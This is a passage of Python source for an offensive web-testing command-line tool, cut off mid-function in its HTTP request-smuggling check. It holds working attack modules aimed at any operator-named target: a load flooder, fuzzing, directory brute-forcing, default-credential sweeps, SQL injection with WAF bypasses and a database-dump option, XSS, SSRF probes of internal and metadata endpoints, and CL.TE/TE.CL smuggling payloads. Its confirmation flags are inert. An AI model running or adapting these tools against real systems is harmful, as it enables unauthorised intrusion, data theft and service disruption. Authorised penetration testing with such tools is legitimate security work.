"""WEBSITE tab — web offensive testing.

Every module sends real requests at a target the operator names and reports
what came back: status, size, timing, reflection context. Findings are only
reported when a discriminating signal separates them from the baseline.
"""

import html
import os
import random
import re
import struct
import time
from html.parser import HTMLParser

import szn
from szn import (DIM, GREEN, GREY, PURPLE, RED, YELLOW, Param,
                 _parser, human, log, register, style)
from modules.common import (CREDS, DIRS, PARAMS, SQLI, SSRF_TARGETS,
                            UPLOAD_NAMES, UPLOAD_TYPES, XSS,
                            entropy, hostport, lines_from, norm_url, now_stamp, parallel,
                            pct, print_table, rand_token, raw_http,
                            read_text, req, report as _report, urllib, write_json,
                            ensure_state)

# Only the tools that hash, connect or open a thread need these; deferring them
# keeps `szn random -h` off the TLS stack.
base64 = szn.lazy("base64")
hashlib = szn.lazy("hashlib")
secrets = szn.lazy("secrets")
socket = szn.lazy("socket")
ssl = szn.lazy("ssl")
threading = szn.lazy("threading")


def _browser():
    """The login client is the same ordered-header, cookie-jar browser the
    scanner uses, so a form that sits behind a bot check still answers.

    Imported on the call, not at module load: scan.py drags http.client in with
    it and most WEBSITE tools never open a login page.
    """
    from modules.scan import Browser
    return Browser


# ------------------------------------------------------------ helpers -------


class FormScan(HTMLParser):
    """Forms, their inputs, and any CSRF-ish token."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.forms: list[dict] = []
        self.inputs: list[dict] = []
        self._current: dict | None = None

    def handle_starttag(self, tag, attrs):
        a = {k.lower(): (v or "") for k, v in attrs}
        if tag == "form":
            self._current = {"action": a.get("action", ""), "method": (a.get("method") or "get").lower(),
                             "inputs": []}
            self.forms.append(self._current)
        elif tag in ("input", "textarea", "select"):
            item = {"name": a.get("name", ""), "type": (a.get("type") or "text").lower(),
                    "value": a.get("value", "")}
            if item["name"]:
                self.inputs.append(item)
                if self._current is not None:
                    self._current["inputs"].append(item)

    def handle_endtag(self, tag):
        if tag == "form":
            self._current = None


def _baseline(url: str, headers: dict | None = None, timeout: float = 10.0):
    return req(url, headers=headers, timeout=timeout)


def _same_shape(a, b, length_slack: float = 0.12) -> bool:
    if a.status != b.status:
        return False
    if a.size() == 0 and b.size() == 0:
        return True
    if a.size() == 0 or b.size() == 0:
        return False
    return abs(a.size() - b.size()) / max(a.size(), b.size()) <= length_slack


def _inject(url: str, param: str, value: str) -> str:
    parts = urllib.parse.urlsplit(url)
    query = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    replaced = False
    for i, (k, _v) in enumerate(query):
        if k == param:
            query[i] = (k, value)
            replaced = True
    if not replaced:
        query.append((param, value))
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                    urllib.parse.urlencode(query), parts.fragment))


def _find_param(url: str) -> str:
    query = urllib.parse.parse_qs(urllib.parse.urlsplit(url).query)
    return next(iter(query), "q")


def _err_sig(text: str) -> str:
    patterns = (
        r"SQL syntax.*MySQL", r"Warning.*mysql_", r"PostgreSQL.*ERROR",
        r"Microsoft OLE DB Provider for SQL Server", r"ORA-\d{4,5}",
        r"SQLite/JDBCDriver", r"unclosed quotation mark", r"quoted string not properly terminated",
        r"syntax error at or near", r"SQLSTATE\[", r"System\.Data\.SQLite",
    )
    for pattern in patterns:
        match = re.search(pattern, text, re.I)
        if match:
            return match.group(0)[:60]
    return ""


# ------------------------------------------------------------- stress -------


def _load(url: str, method: str, data, headers: dict, timeout: float) -> tuple[int, float, str]:
    r = req(url, method, data, headers, timeout=timeout, follow=False)
    return r.status, r.elapsed, r.error


@register("stress", "website", "HTTP load test",
          "szn stress <url> [-n 200] [-c 20] [-m GET]")
def cmd_stress(argv):
    p = _parser("stress", "Fire a fixed request count at the target and report latency.")
    p.add_argument("url")
    p.add_argument("-n", "--count", "--requests", dest="count", type=int, default=200)
    p.add_argument("-c", "--concurrency", "--at-once", dest="concurrency", type=int, default=20)
    p.add_argument("-m", "--method", default="GET")
    p.add_argument("-d", "--data")
    p.add_argument("-H", "--header", action="append", default=[])
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)
    headers = {}
    for raw in a.header:
        k, _, v = raw.partition(":")
        if k.strip():
            headers[k.strip()] = v.strip()

    url = norm_url(a.url)
    started = time.perf_counter()
    results = parallel(lambda _i: _load(url, a.method, a.data, headers, a.timeout),
                       range(a.count), a.concurrency)
    elapsed = time.perf_counter() - started

    latencies = [r[1] * 1000 for r in results]
    codes: dict[int, int] = {}
    for status, _l, _e in results:
        codes[status] = codes.get(status, 0) + 1
    ok = sum(n for s, n in codes.items() if 200 <= s < 400)
    print(style(f"  target   {url}", PURPLE))
    print(style(f"  {a.count} req / {a.concurrency} workers / {elapsed:.2f}s "
                f"= {a.count / max(elapsed, 1e-9):.1f} req/s", DIM, GREY))
    print()
    print_table([(str(s or "ERR"), str(n), f"{100 * n / a.count:.1f}%")
                 for s, n in sorted(codes.items())], ("status", "count", "share"))
    print()
    print_table([("p50", f"{pct(latencies, 50):.0f} ms"), ("p90", f"{pct(latencies, 90):.0f} ms"),
                 ("p99", f"{pct(latencies, 99):.0f} ms"), ("max", f"{max(latencies):.0f} ms"),
                 ("errors", str(a.count - ok))], ("metric", "value"))
    reasons: dict[str, int] = {}
    for _s, _l, err in results:
        if err:
            reasons[err] = reasons.get(err, 0) + 1
    if reasons:
        print()
        print(style("  failure reasons", DIM, GREY))
        for err, n in sorted(reasons.items(), key=lambda kv: -kv[1])[:4]:
            print(style(f"    {n:>4}  {err[:70]}", RED))
    return 0


@register("apistress", "website", "API capacity test with JSON bodies",
          "szn apistress <url> [-n 100] [-c 10] [--template t.json]")
def cmd_apistress(argv):
    p = _parser("apistress", "POST a JSON body at a fixed rate and report how the API holds up.")
    p.add_argument("url")
    p.add_argument("-n", "--count", "--requests", dest="count", type=int, default=100)
    p.add_argument("-c", "--concurrency", "--at-once", dest="concurrency", type=int, default=10)
    p.add_argument("-m", "--method", default="POST")
    p.add_argument("--template", help="JSON file; {{id}} and {{n}} are substituted")
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)
    template = '{"id":"{{id}}","n":{{n}}}'
    if a.template and os.path.isfile(a.template):
        template = read_text(a.template) or template

    def one(i: int):
        body = template.replace("{{id}}", rand_token(10)).replace("{{n}}", str(i))
        r = req(norm_url(a.url), a.method, body,
                {"Content-Type": "application/json", "Accept": "application/json"},
                timeout=a.timeout, follow=False)
        return r.status, r.elapsed, r.error

    started = time.perf_counter()
    results = parallel(one, range(a.count), a.concurrency)
    elapsed = time.perf_counter() - started
    lat = [r[1] * 1000 for r in results]
    codes: dict[int, int] = {}
    for status, _l, _e in results:
        codes[status] = codes.get(status, 0) + 1
    print(style(f"  {a.method} {a.url}  {a.count} req / {a.concurrency} workers", PURPLE))
    print(style(f"  {elapsed:.2f}s  {a.count / max(elapsed, 1e-9):.1f} req/s  "
                f"p50 {pct(lat, 50):.0f} ms  p99 {pct(lat, 99):.0f} ms", DIM, GREY))
    print_table([(str(s or "ERR"), str(n)) for s, n in sorted(codes.items())],
                ("status", "count"))
    return 0


# --------------------------------------------------------------- fuzz -------


@register("fuzz", "website", "discover unexpected application behaviour",
          "szn fuzz <url> [-w wordlist] [--param name] [--method GET]")
def cmd_fuzz(argv):
    p = _parser("fuzz", "Send a payload set and keep only responses that differ from the baseline.")
    p.add_argument("url")
    p.add_argument("-w", "--wordlist", help="file with one payload per line")
    p.add_argument("--param", help="fuzz this query parameter's value instead of the path")
    p.add_argument("-m", "--method", default="GET")
    p.add_argument("--timeout", type=float, default=8.0)
    p.add_argument("--slack", type=float, default=0.12, help="length delta that counts as different")
    a = p.parse_args(argv)

    url = norm_url(a.url)
    base = _baseline(url, timeout=a.timeout)
    if base.error:
        log("err", f"baseline failed: {base.error}")
        return 1
    fallback = list(PARAMS) + [f"../{d}" for d in DIRS]
    payloads = fallback
    if a.wordlist:
        payloads = lines_from(a.wordlist, fallback)
        if len(payloads) == len(fallback) and not read_text(a.wordlist):
            log("warn", f"could not read {a.wordlist} — using the built-in list")
    print(style(f"  baseline {base.status}  {base.size()} B  {base.elapsed * 1000:.0f} ms", DIM, GREY))

    hits = []
    slack = 0.0 if a.param else a.slack
    for payload in payloads:
        if a.param:
            target = _inject(url, a.param, payload)
        else:
            target = url.rstrip("/") + "/" + urllib.parse.quote(payload.lstrip("/"))
        r = req(target, a.method, timeout=a.timeout, follow=False)
        if r.error:
            hits.append((payload[:28], "ERR", r.error[:24]))
            continue
        if not _same_shape(base, r, slack) or abs(r.elapsed - base.elapsed) > 2.0:
            hits.append((payload[:28], str(r.status), f"{r.size()} B  {r.elapsed * 1000:.0f} ms"))
    _report("differing responses", hits, ("payload", "status", "response"))
    print(style(f"  {len(hits)} / {len(payloads)} payloads produced a distinct response",
                DIM, GREY))
    return 0


@register("paramfuzz", "website", "test request parameters with type and boundary payloads",
          "szn paramfuzz <url> [--param name]")
def cmd_paramfuzz(argv):
    p = _parser("paramfuzz", "Type juggling, overflow, null bytes, arrays, unicode per parameter.")
    p.add_argument("url")
    p.add_argument("--param")
    p.add_argument("--timeout", type=float, default=8.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    param = a.param or _find_param(url)
    base = _baseline(url, timeout=a.timeout)
    values = ("1", "0", "-1", "1e309", "9999999999999999999999", "0x10", "1.0",
              "true", "false", "null", "[]", "[1,2,3]", '{"a":1}', "%00", "%0d%0a",
              "\u0000", "\u202e", "Ａ", "'", '"', "<", ">", "&", "=", "%2e%2e%2f",
              "1;", "1|", "1&&", " 1 ", "\t1")
    rows = []
    for value in values:
        r = req(_inject(url, param, value), timeout=a.timeout, follow=False)
        delta = "same" if _same_shape(base, r, 0.02) else "DIFF"
        rows.append((value[:18], str(r.status or "ERR"), f"{r.size()} B", delta))
    print(style(f"  parameter: {param}", PURPLE))
    _report("value matrix", rows, ("value", "status", "size", "vs baseline"))
    return 0


# ---------------------------------------------------------------- dirb ------


@register("dirb", "website", "discover exposed web paths",
          "szn dirb <url> [-w wordlist] [-x ext]")
def cmd_dirb(argv):
    p = _parser("dirb", "Probe a directory wordlist and keep non-baseline answers.")
    p.add_argument("url")
    p.add_argument("-w", "--wordlist")
    p.add_argument("-x", "--ext", help="also try this extension, e.g. php")
    p.add_argument("-c", "--concurrency", "--at-once", dest="concurrency", type=int, default=10)
    p.add_argument("--timeout", type=float, default=6.0)
    a = p.parse_args(argv)
    url = norm_url(a.url).rstrip("/") + "/"
    baseline = req(url + rand_token(12), timeout=a.timeout, follow=False)
    words = list(DIRS)
    if a.wordlist:
        words = lines_from(a.wordlist, DIRS)
        if words == list(DIRS) and not read_text(a.wordlist):
            log("warn", f"could not read {a.wordlist} — using the built-in list")
    if a.ext:
        words += [f"{w}.{a.ext.lstrip('.')}" for w in DIRS]

    def probe(word: str):
        target = url + urllib.parse.quote(word.lstrip("/"))
        r = req(target, timeout=a.timeout, follow=False)
        if r.error or r.status == 0:
            return None
        if r.status == baseline.status and _same_shape(baseline, r, 0.05):
            return None
        return (str(r.status), f"{r.size()} B", word, r.header("location")[:40])

    found = [row for row in parallel(probe, words, a.concurrency) if row]
    print(style(f"  baseline 404 shape: {baseline.status} / {baseline.size()} B", DIM, GREY))
    _report("paths that answer differently", sorted(found), ("status", "size", "path", "location"))
    return 0


# ---------------------------------------------------------------- auth ------

LOGIN_FIELDS = ("username", "user", "email", "login", "uname", "userid", "account")


def _forms(url: str, timeout: float) -> tuple[list[dict], str]:
    r = req(url, timeout=timeout)
    scan = FormScan()
    try:
        scan.feed(r.text)
    except Exception:
        pass
    return scan.forms, r.text


@register("auth", "website", "assess login security: defaults, enumeration, lockout",
          "szn auth <login-url> [--user-field u] [--pass-field p] [--fail-text s]")
def cmd_auth(argv):
    p = _parser("auth", "Try default credentials, then measure user enumeration and lockout.")
    p.add_argument("url")
    p.add_argument("--user-field")
    p.add_argument("--pass-field")
    p.add_argument("--fail-text", default="invalid")
    p.add_argument("--success-text")
    p.add_argument("--timeout", type=float, default=8.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    forms, text = _forms(url, a.timeout)
    if not forms:
        log("err", "no form found on that page")
        return 1
    form = forms[0]
    action = urllib.parse.urljoin(url, form["action"] or url)
    user_field = a.user_field or next(
        (i["name"] for i in form["inputs"] if any(k in i["name"].lower() for k in LOGIN_FIELDS)), "username")
    pass_field = a.pass_field or next(
        (i["name"] for i in form["inputs"] if i["type"] == "password"), "password")
    print(style(f"  form     {action}  ({form['method'].upper()})", PURPLE))
    print(style(f"  fields   {user_field} / {pass_field}", DIM, GREY))

    def attempt(user: str, password: str):
        data = {i["name"]: i["value"] for i in form["inputs"]}
        data[user_field] = user
        data[pass_field] = password
        if form["method"] == "post":
            r = req(action, "POST", urllib.parse.urlencode(data),
                    {"Content-Type": "application/x-www-form-urlencoded"}, timeout=a.timeout)
        else:
            r = req(action + "?" + urllib.parse.urlencode(data), timeout=a.timeout)
        return r

    base = attempt("szn-probe-user", "szn-probe-pass")
    fail_text = a.fail_text.lower()

    def success(r) -> bool:
        if a.success_text:
            return a.success_text.lower() in r.text.lower()
        if r.status != base.status:
            return True
        if base.text and abs(r.size() - base.size()) / max(base.size(), 1) > 0.25:
            return True
        return fail_text not in r.text.lower() and base.text and fail_text in base.text.lower()

    rows = []
    for user, password in CREDS:
        r = attempt(user, password)
        rows.append((user, password, str(r.status), "ACCEPTED" if success(r) else "rejected"))
    accepted = [r for r in rows if r[3] == "ACCEPTED"]
    _report("default credential sweep", rows, ("user", "password", "status", "result"))

    enum_rows = []
    for user in ("admin", "administrator", "root", "szn-no-such-user-9x"):
        r = attempt(user, "definitely-wrong-%s" % rand_token(5))
        enum_rows.append((user, str(r.status), f"{r.size()} B", f"{r.elapsed * 1000:.0f} ms"))
    _report("username probe (message / length / timing)", enum_rows,
            ("user", "status", "size", "time"))

    lock_rows = []
    for i in range(6):
        r = attempt("admin", "wrong-%d" % i)
        lock_rows.append((str(i + 1), str(r.status), f"{r.size()} B"))
        if r.status == 429:
            break
    _report("repeated failure (lockout / throttle)", lock_rows, ("attempt", "status", "size"))
    if accepted:
        print(style(f"  {len(accepted)} default credential pair(s) accepted", RED))
    return 0


# ------------------------------------------------------------- session -----


@register("session", "website", "assess session and cookie weaknesses",
          "szn session <url>")
def cmd_session(argv):
    p = _parser("session", "Cookie flags, session-id entropy, CSRF token presence.")
    p.add_argument("url")
    p.add_argument("--timeout", type=float, default=8.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    r = req(url, timeout=a.timeout)
    if r.error:
        log("err", r.error)
        return 1

    rows = []
    for raw in r.header("set-cookie").split("\n") if r.header("set-cookie") else []:
        if not raw.strip():
            continue
        name = raw.split("=", 1)[0].strip()
        low = raw.lower()
        flags = []
        if "secure" in low:
            flags.append("Secure")
        if "httponly" in low:
            flags.append("HttpOnly")
        if "samesite" in low:
            flags.append(re.search(r"samesite=(\w+)", low).group(1))
        value = raw.split("=", 1)[1].split(";")[0].strip() if "=" in raw else ""
        rows.append((name, str(len(value)), f"{entropy(value):.2f}",
                     " ".join(flags) or "none"))
    _report("cookies", rows, ("name", "len", "entropy", "flags"))

    scan = FormScan()
    try:
        scan.feed(r.text)
    except Exception:
        pass
    csrf = [i["name"] for i in scan.inputs
            if re.search(r"csrf|token|nonce|authenticity|__requestverification", i["name"], re.I)]
    print(style(f"  forms      {len(scan.forms)}", PURPLE))
    print(style(f"  csrf token {', '.join(csrf) if csrf else 'none found'}", PURPLE))

    low = r.text.lower()
    print(style(f"  headers    hsts={'strict-transport-security' in r.headers} "
                f"csp={'content-security-policy' in r.headers} "
                f"xfo={'x-frame-options' in r.headers}", DIM, GREY))
    print(style(f"  cookies    {len(r.headers.get('set-cookie', '').splitlines())} set-cookie line(s)",
                DIM, GREY))
    weak = [row for row in rows if "Secure" not in row[3] or "HttpOnly" not in row[3]]
    if weak:
        print(style(f"  {len(weak)} cookie(s) missing Secure or HttpOnly", YELLOW))
    if not csrf and scan.forms:
        print(style("  form(s) without a CSRF token", YELLOW))
    return 0


# ---------------------------------------------------------------- sqli ------

SQLI_DBMS = {
    "mysql": ("' AND SLEEP({d})-- ", "' AND (SELECT 1 FROM (SELECT SLEEP({d}))x)-- ",
              "' AND BENCHMARK(5000000,MD5(1))-- ", "' OR '1'='1"),
    "postgres": ("';SELECT pg_sleep({d})--", "1' AND 1=(SELECT 1 FROM pg_sleep({d}))--",
                 "'||(SELECT 'a')||'", "1' AND 1=1--"),
    "mssql": ("1;WAITFOR DELAY '0:0:{d}'--", "1' AND 1=1--", "1' AND 1=2--",
              "1;SELECT 1--"),
    "oracle": ("1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',{d})--", "1' AND 1=1--"),
    "sqlite": ("1' AND 1=1--", "1' AND 1=2--", "1' UNION SELECT NULL--"),
}

SQLI_BYPASS = ("'/**/OR/**/1=1--", "'%0aOR%0a1=1--", "' UnIoN SeLeCt NULL--",
               "'+OR+'1'='1", "%27%20OR%201%3D1--", "'||'1'='1")

SQLI_CONTEXTS = (("'", "1' AND '1'='1", "1' AND '1'='2"),
                 ('"', '1" AND "1"="1', '1" AND "1"="2'),
                 (")", "1) AND (1)=(1", "1) AND (1)=(2"))


def _sqli_dbms_from_sig(sig: str) -> str:
    low = sig.lower()
    for name, marker in (("mysql", "mysql"), ("postgres", "postgres"), ("mssql", "sql server"),
                         ("oracle", "ora-"), ("sqlite", "sqlite")):
        if marker in low:
            return name
    if "syntax error at or near" in low or "sqlstate" in low:
        return "postgres"
    return ""


def _strip_reflection(text: str, *needles: str) -> str:
    """Remove the injected payload (raw and percent-encoded) so a reflecting page
    does not read as a differential."""
    for needle in needles:
        if not needle:
            continue
        text = text.replace(needle, "")
        text = text.replace(urllib.parse.quote(needle, safe=""), "")
        text = text.replace(urllib.parse.quote_plus(needle), "")
    return text


@register("sqli", "website",
          "SQL injection testing: error, boolean, union, stacked, time, WAF-bypass",
          "szn sqli <url> [--param name] [--dbms auto] [--delay 3] [--columns 12] [--dump]")
def cmd_sqli(argv):
    p = _parser("sqli", "Every class in one pass, with a baseline and a per-class verdict.")
    p.add_argument("url")
    p.add_argument("--param")
    p.add_argument("--dbms", default="auto",
                   choices=("auto", "mysql", "postgres", "mssql", "oracle", "sqlite"))
    p.add_argument("--delay", "--wait", dest="delay", type=int, default=3)
    p.add_argument("--timeout", type=float, default=12.0)
    p.add_argument("--columns", type=int, default=12, help="ORDER BY walk stops here")
    p.add_argument("--dump", action="store_true",
                   help="after a union hit, try to read version/user/database")
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)

    url = norm_url(a.url)
    param = a.param or _find_param(url)
    base = req(url, timeout=a.timeout)
    if base.error:
        log("err", base.error)
        return 1
    print(style(f"  parameter: {param}   baseline {base.status} {base.size()} B "
                f"{base.elapsed * 1000:.0f} ms", PURPLE))

    rows: list[tuple[str, str, str, str]] = []
    fingerprint = ""
    seen: set[str] = set()
    seen_sigs: set[str] = set()

    def probe(payload: str) -> tuple[object, str]:
        r = req(_inject(url, param, payload), timeout=a.timeout)
        sig = _err_sig(r.text)
        return r, sig

    # 1 — error-based, generic set then the dbms set; identical banners collapse to one row
    dbms_order = (("mysql", "postgres", "mssql", "oracle", "sqlite")
                  if a.dbms == "auto" else (a.dbms,))
    generic = tuple(SQLI) + tuple(p.format(d=a.delay) for name in dbms_order
                                  for p in SQLI_DBMS[name])
    for payload in generic:
        if payload in seen:
            continue
        seen.add(payload)
        r, sig = probe(payload)
        if sig:
            fingerprint = fingerprint or _sqli_dbms_from_sig(sig)
            if sig in seen_sigs:
                continue
            seen_sigs.add(sig)
            rows.append(("error", payload[:30], str(r.status), sig))

    # 2 — boolean pair per quote context, reflection-normalised
    for label, truthy_p, falsy_p in SQLI_CONTEXTS:
        truthy = req(_inject(url, param, truthy_p), timeout=a.timeout)
        falsy = req(_inject(url, param, falsy_p), timeout=a.timeout)
        if truthy.error or falsy.error:
            continue
        t_norm = _strip_reflection(truthy.text, truthy_p)
        f_norm = _strip_reflection(falsy.text, falsy_p)
        if t_norm != f_norm:
            rows.append(("boolean", f"{label} context {truthy_p} vs {falsy_p}",
                         f"{len(t_norm)} vs {len(f_norm)} chars", "differs beyond reflection"))

    # 3 — union: ORDER BY walk, then a NULL column fill against a same-length control
    columns = 0
    for n in range(1, a.columns + 1):
        r, sig = probe(f"1' ORDER BY {n}-- ")
        if sig or r.status >= 500:
            columns = n - 1
            break
    if columns:
        payload = f"1' UNION SELECT {','.join('NULL' for _ in range(columns))}-- "
        r, sig = probe(payload)
        control = req(_inject(url, param, "z" * len(payload)), timeout=a.timeout)
        same = _same_shape(control, r, 0.02) and \
            _strip_reflection(control.text, "z" * len(payload)) == \
            _strip_reflection(r.text, payload)
        rows.append(("union", f"ORDER BY {columns + 1} errors → {columns} column(s)",
                     str(r.status), "reflection only" if same else "union probe differs"))
        if not same and a.dump:
            expr = ("concat(version(),0x7c,user(),0x7c,database())"
                    if a.dbms in ("mysql", "auto") else
                    "version()||'|'||current_user")
            fill = ", ".join([expr] + ["NULL"] * max(0, columns - 1))
            dump = req(_inject(url, param, f"1' UNION SELECT {fill}-- "), timeout=a.timeout)
            text = dump.text
            found = re.search(r"(\d+\.\d+[\w.~+\-]*\|[^\s<\"']{1,40}\|[^\s<\"']{1,40})", text)
            value = found.group(1) if found else ""
            if not value:
                # the row may be split across cells rather than concatenated in one column
                cells = re.search(r"(\d+\.\d+[\w.~+\-]*)</td>\s*<td>([^<]{1,40})</td>\s*<td>([^<]{1,40})",
                                  text)
                if cells:
                    value = "|".join(cells.groups())
            rows.append(("dump", "version|user|database", str(dump.status),
                         value[:60] if value else "no version string in the body"))
    else:
        print(style(f"  union  ORDER BY walk found no column-count error in 1..{a.columns}",
                    DIM, GREY))

    # 4 — stacked queries
    for payload in ("1;SELECT 1--", "1';SELECT 1--", "1;WAITFOR DELAY '0:0:0'--"):
        r, sig = probe(payload)
        if sig or r.status >= 500:
            rows.append(("stacked", payload[:26], str(r.status), sig or f"http {r.status}"))

    # 5 — time-based, per candidate dbms
    for name in dbms_order:
        for template in SQLI_DBMS[name]:
            if "SLEEP" not in template and "pg_sleep" not in template \
                    and "WAITFOR" not in template and "RECEIVE_MESSAGE" not in template:
                continue
            payload = template.format(d=a.delay)
            r = req(_inject(url, param, payload), timeout=a.timeout)
            if r.error:
                continue
            if r.elapsed >= base.elapsed + max(2.0, a.delay * 0.7):
                rows.append(("time", f"{name}: {payload[:30]}", f"{r.elapsed:.1f}s",
                             f"+{r.elapsed - base.elapsed:.1f}s over baseline"))
                fingerprint = fingerprint or name

    # 6 — encoding / keyword-split bypasses, each against a same-length control
    for payload in SQLI_BYPASS:
        r, sig = probe(payload)
        if sig:
            rows.append(("bypass", payload[:30], str(r.status), sig))
            continue
        control = req(_inject(url, param, "z" * len(payload)), timeout=a.timeout)
        same = _same_shape(control, r, 0.02) and \
            _strip_reflection(control.text, "z" * len(payload)) == \
            _strip_reflection(r.text, payload)
        if not same:
            rows.append(("bypass", payload[:30], str(r.status), "differs from same-length control"))

    _report("injection signals", rows, ("class", "payload", "evidence", "detail"))
    print(style(f"  fingerprint  {fingerprint or 'none from error text'}", DIM, GREY))
    if rows:
        classes = sorted({r[0] for r in rows})
        print(style(f"  {len(rows)} signal(s) across {', '.join(classes)} — confirm the "
                    "executable ones with a controlled differential", YELLOW))
    else:
        print(style("  no error, boolean, union, stacked, time, or bypass signal", GREEN))
    return 0


# ----------------------------------------------------------------- xss ------


def _context(text: str, needle: str) -> str:
    idx = text.find(needle)
    if idx < 0:
        return "not reflected"
    window = text[max(0, idx - 60):idx]
    if re.search(r"<script[^>]*>[^<]*$", window, re.I):
        return "in script block"
    if re.search(r"<[^>]*=[\"'][^\"']*$", window):
        return "in attribute value"
    if re.search(r"<!--[^>]*$", window):
        return "in comment"
    if re.search(r"<[^>]*$", window):
        return "in tag"
    return "in text"


@register("xss", "website", "validate cross-site scripting exposure",
          "szn xss <url> [--param name] [--stored-check-url u]")
def cmd_xss(argv):
    p = _parser("xss", "Reflect each payload and classify the context it lands in.")
    p.add_argument("url")
    p.add_argument("--param")
    p.add_argument("--stored-check-url", help="page to re-fetch after submission")
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    param = a.param or _find_param(url)
    probe = req(_inject(url, param, "szn-probe"), timeout=a.timeout)
    if probe.error:
        log("err", f"target unreachable: {probe.error}")
        return 1
    print(style(f"  parameter: {param}   baseline {probe.status} {probe.size()} B", PURPLE))

    rows = []
    for payload in XSS:
        target = _inject(url, param, payload)
        r = req(target, timeout=a.timeout)
        if payload in r.text:
            ctx = _context(r.text, payload)
            raw = "raw" if payload in r.text else "encoded"
            rows.append((payload[:24], ctx, raw, str(r.status)))
        else:
            marker = payload.strip("<>/").split("(")[0]
            if marker and marker in r.text:
                rows.append((payload[:24], "partial", "filtered", str(r.status)))

    if a.stored_check_url:
        check = req(norm_url(a.stored_check_url), timeout=a.timeout)
        for payload in XSS:
            if payload in check.text:
                rows.append((payload[:24], _context(check.text, payload), "stored", str(check.status)))

    _report("reflection", rows, ("payload", "context", "encoding", "status"))
    if rows:
        executable = [r for r in rows if r[1] in ("in script block", "in tag", "in text")]
        print(style(f"  {len(rows)} reflection(s), {len(executable)} in an executable context — "
                    "browser execution still needs a human check", YELLOW))
    else:
        print(style("  no payload reflected", GREEN))

    sinks = ("innerHTML", "outerHTML", "document.write", "eval(", "setTimeout('",
             "dangerouslySetInnerHTML", "v-html", "location.hash")
    found = [s for s in sinks if s.lower() in open_text(url, a.timeout).lower()]
    if found:
        print(style("  DOM sinks in source: " + ", ".join(found), DIM, GREY))
    return 0


def open_text(url: str, timeout: float) -> str:
    r = req(url, timeout=timeout)
    return r.text


# ---------------------------------------------------------------- ssrf ------


@register("ssrf", "website", "validate server-side request forgery exposure",
          "szn ssrf <url> [--param name] [--callback host]")
def cmd_ssrf(argv):
    p = _parser("ssrf", "Point a URL parameter at internal targets and read the difference.")
    p.add_argument("url")
    p.add_argument("--param")
    p.add_argument("--callback", help="host that logs inbound requests")
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    param = a.param or next((k for k in urllib.parse.parse_qs(urllib.parse.urlsplit(url).query)
                             if k in ("url", "uri", "next", "target", "dest", "redirect",
                                      "return", "image", "fetch", "proxy", "site")),
                            _find_param(url))
    base = req(url, timeout=a.timeout)
    print(style(f"  parameter: {param}   baseline {base.status} {base.size()} B", PURPLE))

    targets = list(SSRF_TARGETS)
    if a.callback:
        targets.insert(0, f"http://{a.callback}/ssrf-{rand_token(6)}")
    rows = []
    for target in targets:
        r = req(_inject(url, param, target), timeout=a.timeout)
        body = r.text.lower()
        evidence = ""
        if "root:x:0:0" in body or "[extensions]" in body:
            evidence = "file content returned"
        elif "ami-id" in body or "computemetadata" in body or "meta-data" in body:
            evidence = "metadata service answered"
        elif r.status and not _same_shape(base, r, 0.2):
            evidence = "distinct response"
        elif r.elapsed > base.elapsed + 2.0:
            evidence = f"+{r.elapsed - base.elapsed:.1f}s"
        if evidence:
            rows.append((target[:44], str(r.status), f"{r.size()} B", evidence))
    _report("ssrf probes", rows, ("target", "status", "size", "evidence"))
    if a.callback:
        print(style(f"  check the callback log for a hit from the server's egress IP", DIM, GREY))
    return 0


# ------------------------------------------------------------- smuggle ------


def _smuggle_probe(host: str, port: int, tls: bool, payload: bytes, timeout: float):
    started = time.perf_counter()
    data = raw_http(host, port, payload, timeout, tls)
    return time.perf_counter() - started, data


@register("smuggle", "website", "test HTTP parsing inconsistencies (CL.TE / TE.CL)",
          "szn smuggle <url>")
def cmd_smuggle(argv):
    p = _parser("smuggle", "Send contradictory framing headers and read the timing differential.")
    p.add_argument("url")
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    host, port, tls = hostport(url)
    if not host:
        log("err", "no host in that url")
        return 1
    path = urllib.parse.urlsplit(url).path or "/"

    baseline_payload = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
                        f"User-Agent: szn\r\nConnection: close\r\n\r\n").encode()
    base_time, _ = _smuggle_probe(host, port, tls, baseline_payload, a.timeout)

    probes = {
        "CL.TE": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 6\r\n"
                  f"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\nG"),
        "TE.CL": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 4\r\n"
                  f"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n5c\r\n"
                  "GPOST / HTTP/1.1\r\nHost: x\r\n\r\n0\r\n\r\n"),
        "TE.TE": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 4\r\n"
                  f"Transfer-Encoding: chunked\r\nTransfer-Encoding: x\r\n"
                  f"Connection: close\r\n\r\n0\r\n\r\n"),
        "TE-space": (f"POST {path} HTTP/1.1\r\nHost: {host}\r\nContent-Length: 4\r\n"
                     f"Transfer-Encoding : chunked\r\nConnection: close\r\n\r\n0\r\n\r\n"),
    }
    rows = []
    for label, payload in probes.items():
        elapsed, data = _smuggle_probe(host, port, tls, payload.encode(), a.timeout)
        statuses = re.findall(rb"HTTP/1\.[01] (\d{3})", data)
        note = ""
        if elapsed > base_time + 2.0:
            note = f"+{elapsed - base_time:.1f}s"
        elif len(statuses) > 1:
            note = f"{len(statuses)} responses"
        elif b"400" in data and label != "baseline":
            note = "rejected 400"
        if note:
